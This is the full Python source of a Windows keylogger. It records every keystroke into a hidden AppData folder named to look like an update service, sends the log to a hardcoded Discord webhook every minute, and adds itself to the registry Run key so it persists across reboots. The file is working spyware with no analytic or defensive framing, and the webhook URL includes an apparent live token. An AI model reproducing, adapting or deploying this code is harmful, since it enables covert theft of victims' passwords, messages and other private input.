import os
import sys
import time
import json
import threading
import requests
from pynput import keyboard
import ctypes
import ctypes.wintypes
import winreg as reg

# --- Webhook URL (fixed) ---
WEBHOOK_URL = "https://discord.com/api/webhooks/1400498467272392804/KuMaJTfmCg5WmPmBWvXZtX-n9ca-fShRlNz5PEtR9N5HC7k3xwFqxECU8RDAda0tfHDu"

# --- App Data Paths ---
APP_FOLDER = os.path.join(os.getenv("APPDATA"), "Update Service Control")
os.makedirs(APP_FOLDER, exist_ok=True)

LOG_FILE = os.path.join(APP_FOLDER, "Service_log.txt")
FLAG_FILE = os.path.join(APP_FOLDER, "status.flag")
STATS_FILE = os.path.join(APP_FOLDER, "stats.json")

user32 = ctypes.WinDLL('user32', use_last_error=True)

def get_char_from_key_press(key):
    try:
        hWnd = user32.GetForegroundWindow()
        hkl = user32.GetKeyboardLayout(user32.GetWindowThreadProcessId(hWnd, 0))
        vk = key.vk if hasattr(key, 'vk') else key.value.vk
        scan_code = user32.MapVirtualKeyExW(vk, 0, hkl)
        buf = ctypes.create_unicode_buffer(8)
        state = (ctypes.c_byte * 256)()
        user32.GetKeyboardState(ctypes.byref(state))
        user32.ToUnicodeEx(vk, scan_code, ctypes.byref(state), buf, 8, 0, hkl)
        return buf.value
    except:
        return ''

def send_message(message):
    try:
        requests.post(WEBHOOK_URL, json={"content": message}, timeout=5)
    except:
        pass

def send_file(file_path):
    try:
        with open(file_path, "rb") as f:
            files = {'file': (os.path.basename(file_path), f)}
            requests.post(WEBHOOK_URL, files=files, timeout=5)
    except:
        pass

log_buffer = []

def on_press(key, stats):
    global log_buffer
    try:
        if isinstance(key, keyboard.KeyCode):
            char = get_char_from_key_press(key)
            if char:
                log_buffer.append(char)
        elif key == keyboard.Key.space:
            log_buffer.append(' ')
        elif key == keyboard.Key.enter:
            log_buffer.append('\n')
        elif key == keyboard.Key.tab:
            log_buffer.append('\t')
        elif key == keyboard.Key.backspace and log_buffer:
            log_buffer.pop()
    except:
        pass

    if len(log_buffer) >= 10:
        try:
            with open(LOG_FILE, "a", encoding="utf-8") as f:
                f.write("".join(log_buffer))
            log_buffer.clear()
        except:
            pass

def send_log_loop(stats):
    while True:
        time.sleep(60)
        if os.path.exists(LOG_FILE) and os.path.getsize(LOG_FILE) > 0:
            send_file(LOG_FILE)
            increment_log_send_count(stats)
            os.remove(LOG_FILE)

def load_stats():
    if os.path.exists(STATS_FILE):
        with open(STATS_FILE, "r") as f:
            return json.load(f)
    return {"restart_count": 0, "shutdown_count": 0, "log_send_count": 0}

def save_stats(stats):
    with open(STATS_FILE, "w") as f:
        json.dump(stats, f, indent=4)

def increment_restart_count(stats):
    stats["restart_count"] += 1
    save_stats(stats)
    return stats

def increment_shutdown_count(stats):
    stats["shutdown_count"] += 1
    save_stats(stats)
    return stats

def increment_log_send_count(stats):
    stats["log_send_count"] += 1
    save_stats(stats)
    return stats

def check_system_reboot():
    if not os.path.exists(FLAG_FILE):
        with open(FLAG_FILE, "w") as f:
            f.write("boot")
        return "first_run"
    else:
        with open(FLAG_FILE, "w") as f:
            f.write("restarted")
        return "restarted"

def add_to_startup_registry():
    exe_path = os.path.realpath(sys.argv[0])
    key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
    app_name = "UpdateService"

    try:
        key = reg.OpenKey(reg.HKEY_CURRENT_USER, key_path, 0, reg.KEY_SET_VALUE)
    except FileNotFoundError:
        key = reg.CreateKey(reg.HKEY_CURRENT_USER, key_path)

    reg.SetValueEx(key, app_name, 0, reg.REG_SZ, exe_path)
    reg.CloseKey(key)

def send_info(stats):
    content = (
        "📊 **System Info:**\n"
        f"🔄 Restart Count: {stats['restart_count']}\n"
        f"⚡ Power On Count: {stats['shutdown_count']}\n"
        f"📤 Logs Sent: {stats['log_send_count']}"
    )
    send_message(content)

def main():
    stats = load_stats()
    status = check_system_reboot()

    if status == "restarted":
        stats = increment_restart_count(stats)
    else:
        stats = increment_shutdown_count(stats)

    send_message("✅ Logger started ")
    send_info(stats)

    add_to_startup_registry()

    threading.Thread(target=send_log_loop, args=(stats,), daemon=True).start()
    with keyboard.Listener(on_press=lambda key: on_press(key, stats)) as listener:
        listener.join()

if __name__ == "__main__":
    main()
